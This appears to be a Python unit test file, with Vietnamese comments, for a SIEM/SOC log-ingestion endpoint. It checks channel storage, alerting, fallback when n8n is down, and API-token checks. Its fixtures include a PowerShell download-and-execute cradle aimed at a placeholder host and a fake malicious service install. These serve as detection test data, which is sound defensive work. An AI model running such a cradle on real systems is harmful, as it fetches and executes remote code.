"""Test luồng /ingest (app/app.py) đầu-cuối khi n8n không chạy (fallback) + chặn người lạ bằng API_TOKEN.
Không cần Ollama/n8n: thay analyze_case và notify_n8n_clean bằng mock; CSDL, data/, results/ đều ở thư mục tạm."""
import os
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

BASE = Path(__file__).resolve().parents[1]
for p in (BASE / "core", BASE / "web" / "backend", BASE / "app"):
    sys.path.insert(0, str(p))

from fastapi import HTTPException  # noqa: E402


def setUpModule():
    global TMP, app_mod, siem, soc, analyze
    TMP = tempfile.TemporaryDirectory()
    os.environ["WINLOG_RESULTS_DIR"] = TMP.name  # latency.csv / alerts_log.csv không ghi vào results/ thật
    import siem, soc, analyze  # noqa: E401
    siem.DB_PATH = soc.DB_PATH = Path(TMP.name) / "siem.db"
    import app as app_mod  # nạp app -> siem.install() dùng CSDL tạm ở trên


def tearDownModule():
    for m in (siem, soc):
        if m._db:
            m._db.close()
        m._db = None
    os.environ.pop("WINLOG_RESULTS_DIR", None)
    TMP.cleanup()


def _xml(eid: int, channel: str, rec: int, data: str) -> str:
    return (f'<Events><Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>'
            f'<Provider Name="P"/><EventID>{eid}</EventID><TimeCreated SystemTime="2026-12-11T01:00:0{rec}.0Z"/>'
            f'<EventRecordID>{rec}</EventRecordID><Channel>{channel}</Channel><Computer>VM1</Computer></System>'
            f'<EventData>{data}</EventData></Event></Events>')


class _Req:  # đủ cho is_request_from_n8n: client PowerShell, không phải n8n
    headers = {"user-agent": "Mozilla/5.0 (Windows NT; Windows PowerShell)"}


class IngestFallbackTests(unittest.TestCase):
    def setUp(self):
        siem._events.clear(); siem._seen_keys.clear()
        self.data = tempfile.TemporaryDirectory()
        # E0001 = sự kiện sớm nhất sau khi read_events sắp xếp theo thời gian = 4625 (Security, giây 01)
        self.verdict = {"label": "ALERT", "reason": "brute force", "detected_stages": ["T1110 Brute Force"],
                        "evidence_refs": ["E0001"]}
        self.patches = [mock.patch.object(analyze, "BASE", Path(self.data.name)),
                        mock.patch.object(app_mod, "notify_n8n_clean", return_value=(False, {})),
                        mock.patch.object(analyze, "analyze_case", return_value={"verdict": self.verdict})]
        for p in self.patches:
            p.start()

    def tearDown(self):
        for p in self.patches:
            p.stop()
        self.data.cleanup()

    def test_all_three_channels_stored_and_analyzed(self):
        req = app_mod.IngestRequest(
            client_id="192.168.1.5", hostname="VM1",
            security_xml=_xml(4625, "Security", 1, '<Data Name="TargetUserName">admin</Data><Data Name="IpAddress">10.0.0.8</Data>'),
            powershell_xml=_xml(4104, "Microsoft-Windows-PowerShell/Operational", 2, '<Data Name="ScriptBlockText">iex (New-Object Net.WebClient).DownloadString("http://x")</Data>'),
            system_xml=_xml(7045, "System", 3, '<Data Name="ServiceName">evil</Data><Data Name="ImagePath">C:\\Users\\Public\\e.exe</Data>'))
        resp = app_mod.ingest_logs(req, _Req())

        self.assertIn(resp["verdict"]["label"], ("ALERT", "ALERT_DUPLICATE"))
        # lỗi cũ: log System không được lưu vào SIEM (thiếu clean_sys)
        self.assertEqual({"Security", "Microsoft-Windows-PowerShell/Operational", "System"},
                         {e["channel"] for e in siem._events})
        alert = soc._conn().execute("SELECT raw_log FROM soc_alerts WHERE id LIKE '192.168.1.5|%'").fetchone()
        import json
        self.assertEqual([4625], [e["event_id"] for e in json.loads(alert["raw_log"])["events"]])  # đúng bằng chứng E0001
        case_dir = Path(self.data.name) / "data" / "client_192_168_1_5_live"
        for name in ("security.xml", "powershell.xml", "system.xml"):  # đã đọc xong -> xoá, không phân tích lặp
            self.assertEqual("<Events></Events>", (case_dir / name).read_text(encoding="utf-8"))

    def test_heartbeat_without_events(self):
        resp = app_mod.ingest_logs(app_mod.IngestRequest(client_id="c1", hostname="VM1"), _Req())
        self.assertEqual("NO_NEW_DATA", resp["analysis_status"])


class ApiTokenTests(unittest.TestCase):
    def test_ingest_and_soar_routes_require_token(self):
        guarded = {r.path for r in app_mod.app.routes
                   if any(d.dependency is soc.require_api_key for d in getattr(r, "dependencies", []))}
        self.assertEqual({"/ingest", "/api/alerts/{alert_id}/action"}, guarded)

    def test_token_check(self):
        with mock.patch.dict(os.environ, {"API_TOKEN": "s3cret"}):
            soc.require_api_key("s3cret")
            for bad in ("", "wrong"):
                with self.assertRaises(HTTPException) as cm:
                    soc.require_api_key(bad)
                self.assertEqual(401, cm.exception.status_code)
        with mock.patch.dict(os.environ, {"API_TOKEN": ""}):
            soc.require_api_key("")  # chưa đặt API_TOKEN -> không chặn (chế độ demo cũ)


if __name__ == "__main__":
    unittest.main()
